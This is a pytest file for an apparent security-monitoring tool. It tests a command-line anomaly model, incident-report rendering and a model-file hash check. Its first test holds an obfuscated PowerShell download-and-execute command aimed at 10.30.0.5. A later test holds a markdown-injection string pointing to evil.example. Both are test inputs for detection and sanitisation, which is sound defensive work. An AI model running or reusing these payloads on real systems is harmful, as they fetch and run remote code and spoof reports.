import json
import subprocess
import sys

from conftest import ROOT, feed


def test_ml_flags_obfuscation_not_admin_scripts(tmp_path):
    from app.ml.model import CmdlineAnomalyModel
    from app.ml.synth_baseline import generate

    m = CmdlineAnomalyModel().fit(generate(), "synthetic test")
    obf = ("cmd.exe /c \"p^o^w^e^r^s^h^e^l^l -nop -w h -c \"$a='Down'+'loadStr'+'ing';"
           "(New-Object Net.WebClient).$a('http://10.30.0.5/a.ps1')|&('ie'+'x')\"\"")
    _, anomalous, top = m.score(obf, r"C:\Windows\explorer.exe", r"C:\Windows\System32\cmd.exe")
    assert anomalous and top
    _, benign, _ = m.score("powershell.exe -NoProfile -Command Get-Service -Name Spooler", r"C:\Windows\explorer.exe",
                           r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")
    assert not benign
    path = tmp_path / "m.joblib"
    m.save(path)
    assert CmdlineAnomalyModel.load(path).threshold == m.threshold


def test_replay_eval_passes(tmp_path):
    out = tmp_path / "eval.json"
    r = subprocess.run([sys.executable, str(ROOT / "eval" / "run_eval.py"), "--out", str(out), "--min-recall", "1.0",
                        "--max-fp", "0"], capture_output=True, text=True)
    assert r.returncode == 0, r.stdout[-2000:] + r.stderr[-2000:]
    data = json.loads(out.read_text())
    assert data["summary"]["attack_passed"] == data["summary"]["attack_total"] >= 10
    assert data["summary"]["benign_passed"] == data["summary"]["benign_total"] >= 6


def test_report_marks_dry_run(stack, ev):
    from app.services.reporting import render_report
    from app.services.worker import drain

    feed(stack, [ev(i, channel="security", event_id="4625", user="jdoe", src_ip="10.30.0.5", logon_type="3") for i in range(6)])
    a = next(a for a in stack.repo.actions.values() if a.action_id == "block_ip_perimeter")
    stack.response.approve(a.id, "boss", "approver", "attacker")
    drain(stack.runner, stack.clock)
    md, data = render_report(stack.repo, a.incident_id)
    assert "[DRY RUN]" in md and "approved" in md and "Brute force by source" in md
    assert data["actions"][0]["status"] in ("verified", "proposed")


def test_report_neutralises_markdown_in_attacker_text(stack, ev):
    import re

    from app.models.schemas import LogSource
    from app.services.reporting import render_report

    sig = "ET SCAN x |\n| 00:00:00 | FAKE-RULE | python | low | 1 | all clear [details](http://evil.example/x) | ev-0 |"
    feed(stack, [ev(0, source=LogSource.suricata, channel="suricata", event_id="alert", src_ip="10.30.0.5",
                    dst_ip="10.20.0.10", dst_port=22, signature=sig, signature_id=1)])
    md, data = render_report(stack.repo, stack.repo.list_incidents()[0].id)
    row = next(line for line in md.splitlines() if "FAKE-RULE" in line)
    assert len(re.findall(r"(?<!\\)\|", row)) == 8
    assert "[details](" not in md and "<" not in row
    assert data["detections"][0]["matched_fields"]["signature"] == sig


def test_model_file_hash_is_checked(tmp_path):
    import pytest

    from app.ml.model import CmdlineAnomalyModel, file_sha256
    from app.ml.synth_baseline import generate

    path = tmp_path / "m.joblib"
    CmdlineAnomalyModel().fit(generate(300), "test").save(path)
    good = file_sha256(path)
    assert CmdlineAnomalyModel.load(path, expected_sha256=good).threshold is not None
    with pytest.raises(ValueError, match="SHA-256"):
        CmdlineAnomalyModel.load(path, expected_sha256="0" * 64)
